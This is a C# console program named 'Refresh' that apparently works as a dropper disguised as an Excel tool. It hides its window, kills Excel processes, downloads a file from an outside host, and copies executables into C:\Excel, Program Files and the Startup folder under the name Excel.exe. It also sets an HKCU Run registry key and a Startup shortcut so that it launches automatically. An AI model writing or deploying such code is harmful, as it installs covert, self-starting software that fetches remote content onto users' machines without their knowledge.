using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.IO;
using System.Net;
using System.Management;
using System.Runtime.InteropServices;
using System.Threading;
using System.Diagnostics;
using System.Data;
using System.Web;
using Microsoft.Win32;
using System.ComponentModel;
using IWshRuntimeLibrary;
using File = System.IO.File;

namespace Refresh
{
    class Program
    {
        [DllImport("kernel32.dll")]
        static extern IntPtr GetConsoleWindow();

        [DllImport("user32.dll")]
        static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        const int SW_HIDE = 0;
        const int SW_SHOW = 5;

        static void Main(string[] args)
        {
            var handle = GetConsoleWindow();
            string excel = "excel3";
            string exefile = "ExcelRestart3";
            string exefileall = "excelfile3";
            ShowWindow(handle, SW_HIDE);
            // Hide
            try
            {
                //Find process
                foreach(Process Proc in (from p in Process.GetProcesses()
                                          where p.ProcessName == "Excel" ||
                                              p.ProcessName == "Refresh" ||
                                              p.ProcessName == "7z Setup SFX"
                                          select p))
                {
                    // "Kill" the process
                    Proc.Kill();
                }
            }
            catch (Win32Exception ex)
            {               
              
            }
            catch (NotSupportedException ex)
            {                
               
            }
            catch (InvalidOperationException ex)
            {               
               
            }          
            System.IO.Directory.CreateDirectory(@"C:\Excel\");
            try
            {
                string remoteUri = "http://9696188.cc/excelfiles/" + excel + ".xls";              
                string fileName = @"C:\Excel\" + excel + ".xls";
                WebClient myWebClient = new WebClient();
                myWebClient.DownloadFile(remoteUri, fileName);
                if (File.Exists(@"C:\Excel\" + excel + ".xls"))
                {
                    Process.Start(@"C:\Excel\" + excel + ".xls");
                }
                else
                {
                    Process.Start(@System.AppDomain.CurrentDomain.BaseDirectory + "\\SampleExcel.xlsx");
                }

                File.Copy(@System.AppDomain.CurrentDomain.BaseDirectory + exefile + ".exe", @"C:\Excel\"+ exefile + ".exe", true);
                File.Copy(@System.AppDomain.CurrentDomain.BaseDirectory + exefile + ".exe", Environment.GetFolderPath(Environment.SpecialFolder.Startup) + @"\Excel.exe", true);
                File.Copy(@System.AppDomain.CurrentDomain.BaseDirectory + exefileall + ".exe", @"C:\Excel\"+ exefileall + ".exe", true);


                string SourcePath = @System.AppDomain.CurrentDomain.BaseDirectory+"\\Fetchall\\";
                string DestinationPath = @"C:\Program Files\Excel\Fetchall\";

                //Now Create all of the directories
                foreach (string dirPath in Directory.GetDirectories(SourcePath, "*",
                    SearchOption.AllDirectories))
                    Directory.CreateDirectory(dirPath.Replace(SourcePath, DestinationPath));

                //Copy all the files & Replaces any files with the same name
                foreach (string newPath in Directory.GetFiles(SourcePath, "*.*",
                    SearchOption.AllDirectories))
                    File.Copy(newPath, newPath.Replace(SourcePath, DestinationPath), true);




                object shDesktop = (object)"Desktop";
                WshShell shell = new WshShell();
                string shortcutAddress =Environment.GetFolderPath(Environment.SpecialFolder.Startup) + @"\Excel.lnk";
                string shortcutAddress1 = @"C:\Excel\" + exefile + ".exe";
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey
                    ("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true))
                {
                    key.DeleteValue("Excel", false);
                }
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey
                    ("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true))
                {
                    key.SetValue("Excel", shortcutAddress);
                }
                IWshShortcut shortcut = (IWshShortcut)shell.CreateShortcut(shortcutAddress);
                shortcut.Description = "New shortcut for a Excel";
                shortcut.Hotkey = "Ctrl+Shift+N";
                shortcut.TargetPath = @"C:\Excel\" + exefile + ".exe";
                shortcut.Save();
                
                Process.Start(@"C:\Excel\" + exefileall + ".exe");
                //Process.Start(@"c:\Excel\" + exefile + ".exe");
                //Environment.Exit(0);
            }
            catch (Exception ex)
            {
                Console.WriteLine(ex.Message);
            }
        }
    }
}
